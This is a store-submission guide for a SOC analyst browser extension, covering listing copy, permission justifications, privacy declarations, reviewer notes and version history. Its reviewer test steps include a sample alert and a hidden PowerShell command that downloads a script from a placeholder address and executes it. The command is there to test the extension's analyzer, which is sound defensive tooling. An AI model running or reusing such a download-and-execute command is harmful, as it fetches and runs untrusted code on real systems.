# Store Submission: SOC Analyst Toolkit

Store copy reflecting v0.7.0. This is the single source for everything typed
into the Chrome Web Store Developer Dashboard and Firefox Add-ons (AMO).
Fenced blocks are paste-ready: copy the block contents exactly. The permission
and host lists must match `manifest.json`; `npm test` fails if they drift.

---

## 1. Upload files

Build from a clean tree, then assemble the bundle:

```
bash scripts/build-store-package.sh
bash scripts/build-store-package.sh firefox
bash tests/verify_package.sh
bash scripts/make-store-bundle.sh
```

| Store | File | Notes |
|---|---|---|
| Chrome Web Store | `dist/soc-analyst-toolkit-0.7.0.zip` | Package tab |
| Firefox AMO | `dist/soc-analyst-toolkit-firefox-0.7.0.xpi` | Background rewritten to an event page, `side_panel` / `sidePanel` removed, gecko id added |

`scripts/make-store-bundle.sh` copies both packages, the screenshots, the
promo tiles, this file and the privacy policy into
`dist/store-bundle-<version>/` with a `SHA256SUMS` file.

---

## 2. Chrome Web Store: Store listing tab

**Name** (manifest `name`, 19 of 75 chars)

```
SOC Analyst Toolkit
```

**Summary** (manifest `description`, 115 of 132 chars; the dashboard reads it from the package)

```
Extract, defang, enrich and pivot on IOCs from alerts and command lines. Local-first triage tools for SOC analysts.
```

**Category:** Productivity (Developer Tools also fits; keeping the existing
category preserves ranking history)

**Language:** English

**Detailed description** (plain text; the dashboard does not render Markdown)

```
SOC Analyst Toolkit turns a pasted alert, log line or command line into a clean, searchable list of indicators of compromise (IOCs), then helps you look them up, explain them and share them safely. It runs in the toolbar popup, a floating window, or Chrome's side panel.

EXTRACT
• IPv4/IPv6, CIDR ranges and IP:port, domains, URLs (http, ftp, smb, tcp, ws, ldap, rdp, s3 and more), email addresses
• MD5, SHA-1, SHA-256, SHA-384, SHA-512, ssdeep, TLSH, JA3/JA3S/JA4
• Windows, UNC and Unix file paths, executable and script filenames, registry keys, named pipes, SIDs, GUIDs
• CVE and CWE IDs, MITRE ATT&CK techniques, tactics, software and groups
• Cloud identifiers (AWS ARNs and access key IDs, S3/Azure/GCS URLs), webhook and exfiltration endpoints, onion addresses, ASNs, user agents, JWTs
• Bitcoin, Ethereum, Monero, Litecoin, Tron and Bitcoin Cash addresses, MAC addresses, browser extension IDs
• Labelled alert fields such as Hostname=, User= and ParentImage=
• Defanged input (hxxp, [.], [:], (dot), [at]) is refanged automatically; version numbers and filenames are not mistaken for IPs or domains

LOOK UP
• One-click OSINT links per indicator: VirusTotal, AbuseIPDB, OTX, ipinfo, Shodan, urlscan, URLhaus, MalwareBazaar, crt.sh, MITRE ATT&CK, blockchain explorers and more
• Add your own sources with placeholders ({{IOC}}, {{IOC_B64}}, {{IOC_DEFANGED}}, {{DOMAIN}} and more) and choose which indicator types each one applies to
• Optional enrichment that shows what each source reported, attributed (VT 12/70, AbuseIPDB 85%, URLhaus: listed), with no score or verdict added by the extension: VirusTotal, AbuseIPDB, ipinfo, IPAddress.to, Scamalytics, urlscan, URLhaus, PhishTank, MalwareBazaar, crt.sh, RDAP domain age (flags newly registered domains) and DNS resolution. Bring your own API keys; results are cached and rate-limited
• Context labels (CDN, Cloud, Vendor, Internal, Reserved, Shared hosting, and your own allowlist) say what an indicator is. Low-priority labels stay visible but are skipped by enrichment, graph and exports; CDN and shared hosting are labelled for context only

UNDERSTAND
• Command Line Analyzer explains Windows, Linux and macOS command lines in plain English: 70 heuristics mapped to MITRE ATT&CK techniques and grouped by tactic, decoding of nested Base64, gzip and char-code payloads, and detection of caret, backtick and mixed-case obfuscation
• Relationship graph between indicators, exportable as PNG or SVG
• Ask AI builds a triage prompt for the AI chat you choose, with a preview that redacts usernames, internal IPs and hostnames, emails and secrets before anything is copied

SHARE AND KEEP
• Export CSV, JSON, Markdown, Obsidian, STIX 2.1 bundle or MISP event, with what each enrichment source reported, context labels and optional defanging
• Save named investigations (cases), compare two cases and keep a timeline
• Snippet library for notes, queries and response templates

TOOLS
• Transform workbench (defang/refang, Base64, URL encoding, ROT13, SHA-1/SHA-256 of text, JWT decode, Unix timestamps), live regex tester, URL unfurl, and MD5/SHA-1/SHA-256 file hashing, all local
• Right-click actions on selected text: analyze, OSINT lookups, defang and copy, decode, hash, CyberChef recipes

PRIVACY
Everything is processed and stored in your browser. There is no account, no analytics and no telemetry. Network requests happen only when you open a lookup link or run enrichment (manually, or with auto-enrich after a one-time consent; off by default), and only the indicator value is sent. Private IP addresses are never sent. The extension never contacts AI services. Free and open source (MIT).
```

**Official URL / homepage:** `https://github.com/jergensturdley/analyst-toolkit-main`

**Support URL:** `https://github.com/jergensturdley/analyst-toolkit-main/issues`

**Mature content:** No

### Graphics

| Asset | Size | Source file |
|---|---|---|
| Store icon | 128x128 PNG | `icons/icon128.png` |
| Screenshots (store shows 5) | 1280x800 JPEG | `screenshots/store/screenshot-1..9.jpg` |
| Small promo tile | 440x280 PNG | `tools/store-assets/small-promo.png` |
| Marquee promo tile | 1400x560 PNG | `tools/store-assets/marquee.png` |

Upload screenshots 1 to 5 in order. Captions are in section 6.

---

## 3. Chrome Web Store: Privacy practices tab

### Single purpose description

```
SOC Analyst Toolkit has a single purpose: helping security analysts triage indicators of compromise (IOCs). It extracts IOCs from text the user provides, explains them, links them to threat-intelligence lookups, optionally enriches them with services the user configures, and exports or shares them. Every feature (IOC extraction, command-line analysis, OSINT links, enrichment, allowlist, exports, cases, snippets, the Ask AI prompt builder and text utilities) serves that purpose.
```

### Permission justifications

One block per dashboard field.

**activeTab**

```
Gives the extension temporary access to the current tab only after the user invokes it there: choosing a right-click action on selected text (for example "Defang IOCs (copy to clipboard)") or pressing the snippet keyboard shortcut. The extension uses this grant together with scripting to complete that one action in that tab. It has no standing access to any website.
```

**scripting**

```
Injects the extension's own bundled content script (content.js) into the current tab, only after a user action that granted activeTab. The script writes the result of a right-click action to the clipboard and shows the user's snippet panel. It does not read page content beyond the text the user selected, and no remote code is injected.
```

**contextMenus**

```
Adds right-click entries for selected text: "Analyze with SOC Toolkit", OSINT lookups (VirusTotal, OTX, AbuseIPDB, ipinfo.io, IPAddress.to, MITRE ATT&CK, crypto address), text processing (defang and copy, extract IOCs, URL decode, hash, Base64/hex/ROT13) and CyberChef recipes.
```

**storage**

```
Stores the user's settings, snippets, saved investigations, allowlist, custom lookup sources, the user's own API keys, recent analysis input (optional; forgotten after 24 hours by default) and cached enrichment results, all locally in the browser. Nothing is sent to the developer.
```

**clipboardRead**

```
Used only when the user clicks the Paste button in the IOC input, to place clipboard text into the analyzer. The clipboard is never read at any other time.
```

**clipboardWrite**

```
Used when the user clicks a Copy action: copying IOCs (optionally defanged), file hashes, transform output, exports or the Ask AI triage prompt.
```

**notifications**

```
Shows a short confirmation or error after right-click actions that have no visible interface, such as "Defanged IOCs copied" or a message that the page does not allow extensions. No promotional or background notifications.
```

**sidePanel**

```
Lets the user dock the toolkit in Chrome's side panel (from the popup header, from Settings, or with the optional "open in side panel on toolbar click" setting) so they can triage next to the alert they are reading. It grants no page access.
```

**Host permissions**

```
Each host is an enrichment API that the service worker calls only when the user enriches an indicator (manually, or with auto-enrich after a one-time consent; off by default). Only the indicator value is sent; private IP addresses are never sent. Keyed services are called only after the user adds their own API key.
- www.virustotal.com: IP, domain, URL and file-hash reputation (user API key)
- api.abuseipdb.com: IP abuse reports (user API key)
- ipinfo.io: IP geolocation and ASN
- ipaddress.to: IP reputation and hosting details
- api11.scamalytics.com, api12.scamalytics.com: IP fraud score (user API key; two regional endpoints)
- urlscan.io: search of existing URL scans; a live scan is submitted only when the user clicks "Submit live urlscan scan" (user API key)
- urlhaus-api.abuse.ch: malicious URL lookup (user abuse.ch key)
- mb-api.abuse.ch: MalwareBazaar file-hash lookup (user abuse.ch key)
- crt.sh: certificate transparency records for domains
- checkurl.phishtank.com: phishing URL lookup
- rdap.org: domain registration date, registrar and status via RDAP
- cloudflare-dns.com, dns.google: DNS-over-HTTPS resolution of the domain being enriched (Google is the fallback)
OSINT links open as ordinary browser tabs and need no host permission. The extension does not request <all_urls>.
```

### Remote code

Select **"No, I am not using remote code."** Justification, if asked:

```
All JavaScript is bundled in the package, including the vis-network graph library and the Font Awesome assets. The extension uses no eval, no new Function and no remotely hosted scripts. Responses from enrichment APIs are parsed as JSON data only.
```

### Data usage

Tick these data types. Data leaves the device only at the user's request, to
the services listed above, to perform the core function:

- [x] **Website content**: indicators from text the user selected or pasted are sent to the enrichment services the user enables.
- [x] **Authentication information**: the user's own API keys are sent only to the matching provider.
- [ ] Personally identifiable information, health, financial and payment, personal communications, location, web history, user activity: not collected.

Tick all three certifications:

- [x] I do not sell or transfer user data to third parties, outside of the approved use cases
- [x] I do not use or transfer user data for purposes that are unrelated to my item's single purpose
- [x] I do not use or transfer user data to determine creditworthiness or for lending purposes

**Privacy policy URL**

```
https://github.com/jergensturdley/analyst-toolkit-main/blob/main/docs/PRIVACY.md
```

---

## 4. Permissions reference

Matches `manifest.json` exactly.

**API permissions**, with the warning Chrome shows at install:

| Permission | Install warning | Used by |
|---|---|---|
| `storage` | none | settings, snippets, cases, allowlist, caches |
| `clipboardWrite` | "Modify data you copy and paste" | Copy actions |
| `clipboardRead` | "Read data you copy and paste" | Paste button |
| `contextMenus` | none | right-click actions |
| `notifications` | "Display notifications" | right-click action results |
| `activeTab` | none | user-invoked actions in the current tab |
| `scripting` | none | injects `content.js` after an `activeTab` grant |
| `sidePanel` | none | Chrome side panel (stripped from the Firefox build) |

**Host permissions** (install warning: "Read and change your data on a number
of websites"):

```
https://www.virustotal.com/*
https://api.abuseipdb.com/*
https://ipaddress.to/*
https://api11.scamalytics.com/*
https://api12.scamalytics.com/*
https://ipinfo.io/*
https://urlscan.io/*
https://urlhaus-api.abuse.ch/*
https://mb-api.abuse.ch/*
https://crt.sh/*
https://checkurl.phishtank.com/*
https://rdap.org/*
https://cloudflare-dns.com/*
https://dns.google/*
```

**Not used:** `<all_urls>`, `tabs`, `webRequest`, `cookies`, `history`,
`downloads`, a `content_scripts` block (nothing is injected automatically),
`externally_connectable`.

**Changes since 0.6.2:** added host permissions `https://rdap.org/*`,
`https://cloudflare-dns.com/*` and `https://dns.google/*`. No API permission
changed. Because the host list grew, Chrome may disable the extension after
the update until each user accepts the new permissions; say so in the release
notes.

**Keyboard commands:** `_execute_action` (Ctrl+Shift+S, Cmd+Shift+S on Mac)
and `toggle-snippets` (Alt+Shift+S, changed from Ctrl+Shift+T in 0.7.0).

---

## 5. Notes for reviewers

Paste into Chrome "Test instructions" (Privacy practices tab) and AMO "Notes
to Reviewer".

```
No account or API key is needed to test the core features.
1. Click the toolbar icon. Paste this into the input and click Analyze:
   Alert: beacon from 192.0.2.44 to hxxps://login-update[.]example/verify, dropper C:\Users\Public\upd.exe, hash 44d88612fea8a8f36de82e1278abb02f
2. The IOC list shows each indicator with lookup links. Clicking a link opens the provider in a new tab.
3. Tools tab > Command Line Analyzer: paste  powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://192.0.2.10/a.ps1')"  and click Analyze.
4. Select text on any web page, right-click > "Analyze with SOC Toolkit".
Enrichment (Enrich buttons) asks for consent on first use. Without API keys, ipinfo.io, IPAddress.to, crt.sh, PhishTank, RDAP and DNS still respond; keyed providers report "API key missing" and make no request. Documentation-range IPs such as 192.0.2.44 are treated as non-public and never sent.
The extension has no remote code, no analytics and no server of its own. Source: https://github.com/jergensturdley/analyst-toolkit-main
```

---

## 6. Screenshot captions

Upload in this order. The Chrome Web Store shows up to 5; AMO accepts more
and displays the captions.

1. Paste an alert and get every indicator, typed and deduplicated, with lookup links and what each source reported
2. Enrichment facts from the services you choose, attributed to each source, cached and rate-limited
3. Command Line Analyzer decodes nested payloads and groups each finding by MITRE ATT&CK tactic
4. See how indicators relate, then export the graph
5. Ask AI preview redacts usernames, internal hosts and secrets before anything is copied
6. Context labels (CDN, Vendor, Internal ...) and your allowlist, without hiding anything
7. Export to STIX 2.1, MISP, CSV, JSON or Markdown
8. Save investigations as cases and compare them
9. Triage in the side panel next to the alert

---

## 7. Firefox Add-ons (AMO)

**Name:** `SOC Analyst Toolkit`

**Add-on URL slug:** `soc-analyst-toolkit`

**Summary** (max 250 chars)

```
Extract, defang, enrich and pivot on indicators of compromise from alerts and command lines. Command-line explainer, OSINT links, STIX/MISP export, allowlist and local tools for SOC analysts. No account, no telemetry.
```

**Description:** paste the Chrome detailed description from section 2, then
add this line, since Firefox has no side panel API:

```
Firefox note: the side panel is Chrome-only; use the toolbar popup or the floating window.
```

**Categories:** Privacy & Security; Developer Tools as secondary if offered

**Tags:** `security`, `threat intelligence`, `ioc`, `osint`, `soc`, `incident response`

**License:** MIT License

**Privacy policy:** paste the contents of `docs/PRIVACY.md`.

**Homepage and support:** as in section 2.

**Source code submission:** not required. The package is not minified,
transpiled or bundled by a build tool; `scripts/build-store-package.sh` only
copies files and rewrites `manifest.json`. Third-party code, unmodified:
`vis-network.js` (vis-network standalone UMD build,
https://github.com/visjs/vis-network) and Font Awesome Free CSS and webfonts
(https://fontawesome.com).

**Data collection declaration**
(`browser_specific_settings.gecko.data_collection_permissions`, added by the
Firefox build):

```
{ "required": ["none"], "optional": ["websiteContent"] }
```

- Nothing is collected by default, so Firefox shows no data prompt at install.
- Manual enrichment, OSINT links and right-click lookups send only the
  indicator the user acted on, on a single deliberate click (implicit consent,
  AMO policy 6.2.2.2).
- Auto-enrich sends indicators without a per-indicator click, so it uses the
  optional `websiteContent` permission. Turning on the auto-enrich toggle calls
  `browser.permissions.request({ data_collection: ["websiteContent"] })` from
  that click; declining leaves auto-enrich off. Each auto-enrich run re-checks
  the grant, and revoking it in about:addons turns auto-enrich off
  (`features/data_consent.js`).
- Firefox 128 to 139 have no built-in data consent; there the in-app consent
  dialog shown before the first enrichment is the consent experience.

When AMO asks what the optional data is used for:

```
Website content: when the user turns on auto-enrich, indicators (IP addresses, domains, URLs, file hashes) extracted from text the user pasted or selected are sent to the enrichment services the user enabled in Settings, to show what each service reports about them. Nothing else from web pages is read or sent.
```

**Compatibility:** Firefox 128 or later, desktop. Android not tested.

---

## 8. Version history

| Version | Date | Notes |
|---|---|---|
| 0.7.0 | 2026-12-11 | QA audit fixes (enrichment retries, rate limits, caching, privacy, IOC extraction accuracy and speed); new IOC types; deeper command-line decoding and rules; allowlist with context labels (CDN, Vendor, Internal...); source-attributed evidence instead of risk scores; calmer UI with seven new themes; STIX 2.1 / MISP export; Ask AI redaction preview; named cases; RDAP and DNS enrichment; MD5 file hashing; OSINT URL placeholders |
| 0.6.2 | 2026-10-30 | Command Line Analyzer: local heuristics explain Windows and sh/bash command lines in plain English, with obfuscation stripping, inline Base64 decoding, MITRE links, and OSINT pivots; tabs reordered (Tools second) |
| 0.6.1 | 2026-10-26 | Actions menu moved to the toolbar; IOC results scroll full-height with a compact type tally; browser extension ID detection; Scamalytics IP enrichment; host permissions trimmed to API hosts; threat.rip removed (offline) |
| 0.6.0 | 2026-10-07 | Tools tab hardening: safer live regex (match cap, screen-reader summary), keyboard- and touch-friendly resize grips, reliable card state persistence |
| 0.5.8 | 2026-10-02 | Tools tab: transform workbench, live regex tester, URL unfurl, relocated file hashing on collapsible and resizable cards; Notes tab removed |
| 0.5.7 | 2026-10-02 | Chrome side panel (dock from the popup header or Settings, optional toolbar-click docking) with a responsive narrow layout shared with small floating windows; version-drift CI guard; screenshot pipeline fixes |
| 0.5.6 | 2026-10-02 | Sidebar navigation and a resizable floating window with Esc-to-close; OSINT links open in background tabs so the popup stays open; 28 fixes across IOC parsing, popup state and enrichment agents |
| 0.5.5 | 2026-09-30 | Live IOC results search box; expand/collapse-all-links choice remembered; toggle-state, version-label and packaging fixes |
| 0.5.4 | 2026-09-21 | Opt-in auto-enrichment (first 5 per type), verdict chips with inline enrichment summaries, single grouped Actions menu, enrichment panel close, collapsible IOC relation graph |
| 0.5.3 | 2026-09-09 | IPAddress.to enrichment source and OSINT link; GreyNoise removed (service discontinued); per-field copy buttons on enrichment cards |
| 0.5.2 | 2026-08-14 | Firefox (AMO) support; floating-window and snippet fixes; settings merge fix |
| 0.5.1 | 2026-07-11 | VirusTotal URL report route, CSP-safe buttons, CSV export hardening, clipboardRead for Paste |
| 0.5.0 | 2026-07-08 | IOC table refactor, shared prompt module, privacy docs, consent UI |

---

## 9. Pre-submission checklist

- [ ] `npm test` green and `bash tests/verify_package.sh` passes
- [ ] Packages built from a clean tree at the release tag
- [ ] Manifest `description` equals the summary in section 2 (checked by `npm test`)
- [ ] Screenshots 1 to 5 uploaded in order; promo tiles uploaded
- [ ] Privacy practices fields pasted from section 3; data usage boxes match
- [ ] Privacy policy URL resolves on `main` after the merge
- [ ] Release notes mention the new host permissions and the Alt+Shift+S shortcut
